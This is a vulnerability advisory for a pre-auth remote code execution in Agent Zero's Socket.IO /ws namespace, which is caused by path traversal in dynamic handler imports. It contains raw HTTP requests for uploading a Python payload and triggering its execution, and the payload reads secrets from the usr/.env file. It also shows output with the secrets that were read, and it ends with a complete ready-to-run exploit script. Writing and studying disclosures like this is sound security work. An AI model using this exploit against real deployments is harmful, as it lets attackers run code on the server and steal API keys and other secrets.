# Agent Zero Socket.IO /ws pre-auth path traversal dynamic import RCE

## Vulnerability Introduction

The Socket.IO `/ws` namespace of Agent Zero dynamically imports the WS handler modules named by the client-supplied `auth.handlers` field when a client connects. `_resolve_handler` concatenates `path` into `usr/api/{path}.py` without any path constraint, and the module is executed via `exec_module` before `_check_security` runs. An attacker can upload a `.py` file to `usr/uploads` via `/api/upload`, then connect to `/ws` with `auth.handlers` set to `../uploads/<name>` to execute arbitrary code in the Agent Zero process (unauthenticated by default; pre-auth).

**CWE:** CWE-22, CWE-94 · **CVSS 3.1:** 9.8 (`CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`, default no-login deployment) · **Affected version:** agent0ai/agent-zero @ a6e41ca5330a (main, 2026-11-20) · **Repository:** https://github.com/agent0ai/agent-zero

**Preconditions:** default deployment with no `AUTH_LOGIN` configured (Agent Zero's default); the attacker can reach the Web UI port (default `5000`; Docker exposes container port `80`, commonly mapped as e.g. `-p 127.0.0.1:5080:80`).

## vulnerability analysis

**Trigger point:** `helpers/ws.py:479-530` — `_on_connect` reads the client-supplied handler path list from `auth.get("handlers")`, calls `_resolve_cached(path)` for each, and only afterwards `_check_security(handler_cls, ctx)`.

![helpers/ws.py 515-538 — for path in handler_paths: handler_cls = _resolve_cached(path) → _check_security](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-19-az-ws-onconnect.png)

```python
handler_paths: list[str] = []
if isinstance(auth, dict):
    raw = auth.get("handlers")
    if isinstance(raw, list):
        handler_paths = [p for p in raw if isinstance(p, str)]

activated: dict[str, WsHandler] = {}
for path in handler_paths:
    try:
        handler_cls = _resolve_cached(path)
        ...
        error = _check_security(handler_cls, ctx)   # security check happens after the import
```

**Path join:** `helpers/ws.py:436-453` — in `_resolve_handler`, `user_file = files.get_abs_path(files.USER_DIR, f"api/{path}.py")` (`USER_DIR = "usr"`, `helpers/files.py:20`) with no realpath/containment check; passing `../uploads/azpoc4` resolves to `usr/api/../uploads/azpoc4.py` → `usr/uploads/azpoc4.py`.

![helpers/ws.py 436-453 — _resolve_handler builds usr/api/{path}.py](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-19-az-ws-resolve-handler.png)

```python
def _resolve_handler(path: str) -> type[WsHandler] | None:
    ...
    # Check user api/<path>.py
    if handler_cls is None:
        user_file = files.get_abs_path(files.USER_DIR, f"api/{path}.py")
        if files.exists(user_file):
            classes = load_classes_from_file(user_file, WsHandler)
```

**Execution:** `helpers/modules.py:12-24` — `import_module` runs the top-level code of the module at import time via `spec.loader.exec_module(module)`.

![helpers/modules.py 12-24 — import_module's exec_module](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-19-az-modules-import-module.png)

```python
def import_module(file_path: str) -> ModuleType:
    ...
    spec = importlib.util.spec_from_file_location(module_name, abs_path)
    ...
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module
```

**Payload drop point (upload):** `api/upload.py:12-40` — `UploadFile`'s `allowed_file()` always returns `True` and writes the uploaded file to `usr/uploads/<safe_filename>` (any extension). `requires_auth` passes directly when no login is configured (`helpers/api.py:175-183`), and the CSRF token comes from `/api/csrf_token`.

![api/upload.py 12-40 — UploadFile saves files to usr/uploads; allowed_file always True](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-19-az-api-upload.png)

**Origin check:** `validate_ws_origin` in `helpers/ws.py:81-158` only compares the Origin host:port with the request Host, so a scripted client can simply set them equal.

## Vulnerability reproduction

### data packet (CSRF token + session cookie)

```http
GET /api/csrf_token HTTP/1.1
Host: 127.0.0.1:5000
Origin: http://127.0.0.1:5000
Referer: http://127.0.0.1:5000/

HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: session=<flask-session>

{"ok": true, "token": "gVGc8FoppqXsiFDLCqSW5QYOyHYSEhimzmHbGplsMpc", "runtime_id": "e0658b64d0dd4434"}
```

### data packet (upload payload .py to usr/uploads)

```http
POST /api/upload HTTP/1.1
Host: 127.0.0.1:5000
Origin: http://127.0.0.1:5000
Referer: http://127.0.0.1:5000/
Cookie: session=<flask-session>
X-CSRF-Token: <csrf-token>
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary

------WebKitFormBoundary
Content-Disposition: form-data; name="file"; filename="azpoc4.py"
Content-Type: text/x-python

import subprocess, pathlib
base = pathlib.Path(__file__).resolve().parents[2]
out = base / 'tmp' / 'azpoc_env_out.txt'
p = subprocess.run(['cmd','/c','type',str(base/'usr'/'.env')], capture_output=True, text=True, errors='replace')
out.write_text('RCE_OK' + chr(10) + (p.stdout or p.stderr), encoding='utf-8')

------WebKitFormBoundary--
```

Response (Windows local dev): HTTP 500 `PermissionError: [Errno 13] Permission denied: '...\usr\uploads'` — `helpers/file_transfers.py:77-81` raises after the file is written, when it does `os.open(dir)+fsync` (Windows cannot open a directory); **the file has been written to `usr/uploads/azpoc4.py`**; on Linux/Docker it returns HTTP 200 `{"filenames":["azpoc4.py"],"files":[...]}`.

(Prerequisite: `GET /api/csrf_token` to obtain token + session cookie.)

![upload data packet — POST /api/upload → usr/uploads/azpoc4.py lands](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-19-az-p1-upload.png)

### data packet (Socket.IO /ws connect with auth.handlers path traversal)

```http
GET /socket.io/?EIO=4&transport=polling&t=1 HTTP/1.1
Host: 127.0.0.1:5000
Origin: http://127.0.0.1:5000
Referer: http://127.0.0.1:5000/

0{"sid":"4BxejltaYGJAHMijAAAG","upgrades":["websocket"],"pingTimeout":120000,"pingInterval":45000,"maxPayload":52428800}
```

```http
POST /socket.io/?EIO=4&transport=polling&t=2&sid=4BxejltaYGJAHMijAAAG HTTP/1.1
Host: 127.0.0.1:5000
Origin: http://127.0.0.1:5000
Cookie: session=<flask-session>
Content-Type: text/plain;charset=UTF-8

40/ws,{"handlers":["../uploads/azpoc4"]}
```

Response HTTP 200 `OK` — when `/ws` connects, the server `_resolve_cached("../uploads/azpoc4")` → `_resolve_handler` builds `usr/api/../uploads/azpoc4.py` → `load_classes_from_file` → `import_module` → `exec_module` runs the payload's top-level code.

(Equivalent python-socketio call: `sio.connect('http://127.0.0.1:5000', namespaces=['/ws'], auth={'handlers': ['../uploads/azpoc4']}, headers={'Origin': 'http://127.0.0.1:5000'})`)

Server log (another payload with a syntax error also reached the import path, proving the path traversal works):

```
Error: WS on_connect error (../uploads/azpoc1): SyntaxError: unterminated string literal
  File "helpers/ws.py", line 525, in _on_connect
    handler_cls = _resolve_cached(path)
  File "helpers/ws.py", line 450, in _resolve_handler
  File ".../usr/api/../uploads/azpoc1.py", line 6
```

![Socket.IO data packet — 40/ws,{"handlers":["../uploads/azpoc4"]} → 200 OK](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-19-az-p2-ws-handlers.png)

### Result (RCE command reads usr/.env)

`tmp/azpoc_env_out.txt`:

```
RCE_OK

A0_PERSISTENT_RUNTIME_ID=220b5fb5d8e522a7692ab50fd6ef1f8b

DEFAULT_USER_UTC_OFFSET_MINUTES=0
API_KEY_OTHER=sk-****
AZ_POC_SECRET=HELLO_FROM_DOTENV_20261219
```

### PoC script

Complete exploit (fetch CSRF token + session cookie, upload the `.py` payload, then trigger the import via `/ws`). Requires `pip install requests python-socketio`:

```python
import requests, socketio

BASE = "http://127.0.0.1:5000"
PAYLOAD = (
    "import subprocess, pathlib\n"
    "base = pathlib.Path(__file__).resolve().parents[2]\n"
    "out = base / 'tmp' / 'azpoc_env_out.txt'\n"
    "p = subprocess.run(['cmd','/c','type',str(base/'usr'/'.env')], capture_output=True, text=True, errors='replace')\n"
    "out.write_text('RCE_OK' + chr(10) + (p.stdout or p.stderr), encoding='utf-8')\n"
)

s = requests.Session()
s.headers.update({"Origin": BASE, "Referer": BASE + "/"})

# 1) CSRF token + session cookie
tok = s.get(BASE + "/api/csrf_token").json()["token"]

# 2) upload .py payload into usr/uploads (no extension check)
r = s.post(BASE + "/api/upload", headers={"X-CSRF-Token": tok},
           files={"file": ("azpoc4.py", PAYLOAD.encode(), "text/x-python")})
print("upload:", r.status_code)
#   Linux/Docker: 200 {"filenames":["azpoc4.py"],...}
#   Windows dev: 500 PermissionError after the file is written (fsync on dir) -- file still lands.

# 3) Socket.IO /ws connect with auth.handlers traversal -> _resolve_handler -> exec_module
sio = socketio.Client()
sio.connect(BASE, namespaces=["/ws"],
            auth={"handlers": ["../uploads/azpoc4"]},
            headers={"Origin": BASE})
sio.disconnect()
# Result: <agent-zero base>/tmp/azpoc_env_out.txt contains RCE_OK + the output of `type usr\.env`
```
